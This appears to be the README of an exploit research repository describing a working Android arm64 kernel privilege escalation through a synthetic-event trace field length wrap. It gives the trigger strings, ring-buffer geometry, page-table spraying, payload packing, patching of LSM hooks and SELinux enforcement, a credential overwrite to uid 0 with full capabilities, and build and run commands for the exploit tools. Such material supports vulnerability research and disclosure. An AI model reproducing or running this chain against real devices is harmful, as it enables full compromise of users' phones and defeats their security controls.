<!-- SPDX-License-Identifier: MPL-2.0 -->
<!-- Copyright (C) 2026 UNNUM-769c88155844 research contributors -->

# UNNUM-769c88155844 — Synthetic-event `long[]` stack field 32-bit length wrap → deterministic OOB write → Shell-domain LPE (Android arm64)

English | [简体中文](README.zh-CN.md)

Clean-room research on UNNUM-769c88155844 (`kernel/trace/trace_events_synth.c`,
fixed in `769c88155844`) on the OnePlus 16 (PYB110, Android 17, kernel
`6.18.21-android17-5-g5489049a8442-ab16881216-4k`, boot
`b35a0e94-70a5-4cdd-b250-c0ef139483a3` slide `0x24bf000000`, and boot
`589f8b9b-fc7f-4b58-a4cd-8af4accf13fe` slide `0x1b65200000`).

When the low 32 bits of the first qword of a synthetic event's `long[]` stack
field satisfy `(u32)(v + 1) * 8 ≡ 0 (mod 2^32)` (e.g. `0xffffffff`), the
reserved field length wraps to 0 and the event reserves only 20 bytes.
`trace_stack()` then copies up to 128 bytes to `entry + 16`, i.e. 128 bytes
past the event end with no race.  Placed at ring offset `T = 4056`, the copy
covers the 4-byte page tail and 124 bytes of the physically adjacent page.
After shrinking the trace ring and spraying 2 MiB-aligned page-table pages,
that neighbour page is one of our PTE pages and the 124 bytes become 15
crafted PTEs.  Two OOB rounds plus a repair round give a full Shell-domain
(uid 2000, SELinux Enforcing, no window) privilege escalation to
`uid=0`, `CapEff=0x1ffffffffff`.

## Status

| Item | Value |
|---|---|
| ID | UNNUM-769c88155844 (fix `769c88155844`) |
| Type | synthetic event `long[]` stack field 32-bit length wrap → deterministic OOB write (128 B per field, up to 8192 B with 64 fields) |
| Component | `kernel/trace/trace_events_synth.c` (`trace_event_raw_event_synth`, `trace_stack`), `trace_events_hist.c` |
| Target | OnePlus PYB110, Android 17, `6.18.21-android17-5-g5489049a8442-ab16881216-4k` |
| Fix | `769c88155844`; device unpatched (`synth_stack_size` absent from ksyms; old `trace_stack` loop) |
| Start | Shell (uid 2000, `u:r:shell:s0`, groups `uhid`/`readtracefs`, CapEff=0), SELinux Enforcing, no window |
| Primitive | deterministic cross-page OOB write with controlled 128 B content; target page = reclaimed PTE page (page-table spray after ring shrink) |
| Chain | round1 15 PTEs → LSM `static_call` keys + `selinux_state.enforcing=0` → `capset` + `setresuid(0)` → uid 0 + permissive → restore keys → task list walk → cred read (99163 string read) → pre-round2 TLB flush → round2 maps cred page → write gid=0 + caps `0x1ffffffffff` → repair round (zero-page PTEs) → readback → cleanup; 2/2 on new boot (`fail_count=0`) |
| Uses | U1 KASLR slide + pa_base; U2 cross-page OOB write into our PTE page; U3 Shell-domain LPE chain (uid 0 + full caps); see `docs/DESIGN.zh.md` |
| Limits | constants for `g5489049a8442`; needs tracefs 0666 files + `/dev/uhid` (Shell domain; App Enforcing unreachable); slide/pa_base derived at runtime; neighbour PTE page ownership double-signature check; repair round mandatory before exit |

## Root cause

`trace_event_raw_event_synth()` stores the reserved length in a 32-bit
`unsigned int len` (`trace_events_synth.c:506`):

```c
len = *((unsigned long *)str_val) + 1;   // u64 -> unsigned int truncation
len *= sizeof(unsigned long);            // u32 multiply wraps
```

For `low32(stack[0]) ∈ {0x1fffffff, 0x3fffffff, …, 0xffffffff}` the product is
0, so a single `long[]` field reserves 8 bytes and the event length is 20 bytes.
`trace_stack()` then computes `data_offset = 16` and `memcpy`s 128 bytes
(16 non-zero qwords) with no bounds check against the reservation.  The hist
trigger side (`hist_field_stack`, `event_hist_trigger`) lacks the same
`HIST_STACKTRACE_DEPTH` bounds check.

## Primitive

- Trigger: synthetic event `cc769 long[] st`; `enable_event:synthetic:cc769`
  on `kmem:rss_stat` (soft mode) + hist
  `hist:keys=common_pid:v=size+0xCONST:onmatch(kmem.rss_stat).cc769($v) if common_pid==PID && member==1 && size==0xS`
  — a signed `size + CONST` expression passes `check_synth_field` for the
  signed 8-byte `long[]` field; `CONST` makes `v = input_buf` (the uhid
  `input_buf` address leaked via the raw `kmem:kmalloc` event).
- Ring placement: reset, fill with `trace_marker` padding `34×write(94) + 1×write(88)`
  = `34×116 + 112 = 4056`, verify `per_cpu/cpuN/stats` (`35/4056`), then fault
  one anonymous page to emit `rss_stat` (`36/4076`, event = 20 B).
- Copy geometry at `T=4056`: event ring `4056..4075` (phys `4072..4091`);
  128-byte copy from phys `4092` → 4 bytes at page tail `4092..4095` (q0 low
  32 bits = wrap value) + 124 bytes at neighbour page offsets `0..123`
  (PTE[0..14] + 4 bytes of PTE[15]).
- Page reclaim: write `buffer_size_kb=7` (2 pages/CPU, frees ~32,888 order-0
  UNMOVABLE pages) → read-fault one address per 2 MiB region of a 32–48 GB
  anonymous mapping on the same CPU to allocate PTE pages (`GFP_PGTABLE_USER`,
  read faults map the shared zero page and do not touch `rss_stat`) → grow to
  3 pages (`buffer_size_kb=11`) → new page N1 is inserted between head and
  tail; its physical neighbour is verified via the 99163 string read
  (`PTE[0]==PTE[1]==PTE_zero`, `PTE[2]==PTE[3]==0`, plus 15/64/511 == 0).
- Payload packing (`V[k]` = target PTE[k], `V[15]=0`): `q0 = 0xffffffff |
  (V[0]&0xffffffff)<<32`; `q_k = (V[k-1]>>32) | (V[k]&0xffffffff)<<32`;
  `q15 = V[14]>>32`.  Written into `uhid->input_buf` via `uhid_char_write`
  (128 bytes; returns `-EOPNOTSUPP` after the copy).

## Verified chain

- **Round 1**: PTE[0] = zero-page special PTE, PTE[1..14] = 14 consecutive
  kernel `.data` pages from `PA_K = pa_base + 0x2991000` (PTE[1] → LSM
  `static_call` key page; PTE[10] → `selinux_state` page).  Scan the sprayed
  regions for PTE[1] → `capable_0`; verify the 7 slot pointers match one slide.
- Patch `capable_0/1/2 → bpf_lsm_capable`, `capset_0/1/2 → bpf_lsm_capset`
  (same prototype → passes kCFI; BTI landing pad), `selinux_state.enforcing=0`.
  `capset(0x1ffffffffff)` + `setresuid(0,0,0)` → `uid=0` (with
  `bpf_lsm_capset` the real subset check is bypassed, so capset does not
  assign creds; full caps are written directly below).  Restore the 5 keys
  immediately.
- **Round 2**: task-list walk from `init_task` to our `task_struct`, read
  `task->cred`, verify via 99163, then `mprotect(PROT_NONE)→mprotect(PROT_READ|WRITE)`
  on the region to flush stale TLB entries for the same 64-byte PTE line
  (pre-round2 TLB flush; mprotect only modifies protection bits and flushes —
  no rmap/refcount on the kernel image pages).  Round 2 maps the cred
  physical page at PTE[3]; write `gid=0`, `cap_inheritable/permitted/effective/bset
  = 0x1ffffffffff` → `CapEff=0x1ffffffffff`, `uid=0 gid=0`.
- **Repair round**: same OOB with `V[0..14] = PTE_zero`, `V[15]=0`; read back
  neighbour `PTE[0]==PTE[1]==PTE_zero` via 99163; `mprotect(PROT_NONE→PROT_READ)`
  and verify reads return 0; restore tracefs state (`synthetic_events`,
  triggers, `buffer_size_kb`, `error_log` truncate by root, `enforce=1`).

Details: `docs/DESIGN.zh.md`, `docs/STATIC_CHECK.zh.md`, `docs/VALIDATION.zh.md`,
`docs/INCIDENT.zh.md`.

## Build and run

```sh
make                 # builds all tools into bin/
```

On device (Shell domain, Enforcing):

```sh
./bin/probe769c                                      # Stage 1: in-page wrap
./bin/stage4a_769c 0x24bf000000 4080 5               # Stage 4a: safe geometry
./bin/lpe769c 0x1b65200000 3968 5 0xc7800000 8       # full chain (v11)
./bin/lpe769c 0x1b65200000 3984 5 0xc7800000 8
```

Arguments of `lpe769c`: `<slide> <spray_n> <read_cpu> <pa_base> <spray_b>`.
Root is used only to prepare/verify tracefs state and truncate `error_log`.

## Validation (2026-12-29)

- `evidence/stage1_769c_final_run1.log`: Stage 1 `fail_count=0` (`18/2000 → 19/2020`,
  `fields[0]={16,128}`, hist var = `input_buf`).
- `evidence/stage3_769c_a4096_4.log`: root-only calibration; `P→Q(N1)` order and
  `N1` neighbour `q0=0x1600000ca142fc3`.
- `evidence/stage4a_A4080.log`: safe geometry `fail_count=0` (event header at 4056,
  length 20).
- `evidence/lpe769c_r4072.log` (v1) and `evidence/lpe769c3_r3984.log` (v3): old boot
  `b35a0e94`; v3 full chain with cred write, `fail_count=0`.
- `evidence/lpe_v10_r4000.log`: stale-TLB evidence on new boot (round2 exact
  `106/12236`, but cred read hit round1 PTE[3] mapping `0xe6cb40e8`).
- `evidence/lpe_v11b_r3968.log`, `evidence/lpe_v11c_r3984.log`: new boot `589f8b9b`,
  v11 with pre-round2 TLB flush, target_idx=0 and 2, `fail_count=0`,
  `CapEff=0x1ffffffffff`, `uid=0 gid=0`, repair readback PASS.
- `evidence/incident_20261229_umount_mnt.log`: sanitized excerpt of the unrelated
  `__umount_mnt` panic during the old boot; see `docs/INCIDENT.zh.md`.
- Device state after runs: `enforce=1`, boot unchanged, `tracing_on=0`,
  `synthetic_events` only vendor items, trigger empty, `error_log` 0, no oops.

## Files

- `tools/lpe769c.c`: full chain (Stage 4/5) — uhid leak, page-table spray, round1,
  key patch, cred read/write, pre-round2 TLB flush, repair round, cleanup.
- `tools/probe769c.c`: Stage 1 in-page wrap verification.
- `tools/calib769c2.c`: root-only ring/neighbour calibration.
- `tools/stage4a_769c.c`: safe geometry (padding + stats, no OOB payload).
- `tools/diag_task.c`, `tools/diag_keys.c`, `tools/kpfscan.c`,
  `tools/probe_fault_events.c`, `tools/probe_hist_kfree.c`: diagnostics.
- `docs/STATIC_CHECK.zh.md`: static check (source, arithmetic, device binary,
  reachability).
- `docs/DESIGN.zh.md`: full LPE design (geometry, payload, escalation, repair,
  risks, stages, constants).
- `docs/VALIDATION.zh.md`: validation records and file hashes.
- `docs/INCIDENT.zh.md`: old-boot panic diagnosis and tool hardening.
- `evidence/`: on-device logs (sanitized).
- `device/pyb110-g5489049/`: target kernel config and link-time symbols.

## Related research

- `AwesomeHyper/CVE-2026-143222`: AF_UNIX GC overlap UAF read → App-domain
  KASLR/direct-map leak (same device).
- `AwesomeHyper/CVE-2026-53362`: IPv6 fraggap heap OOB write → arbitrary 32-bit
  add/sub via `sock_rmem_free` (same device).
- `AwesomeHyper/UNNUM-0211c538cc7b`, `AwesomeHyper/CVE-2026-99163`: perf hardware
  skid and tracefs string-field read primitives (same device).
- `AwesomeHyper/CVE-2026-72402`: BPF verifier map-pointer leak (App+window path).
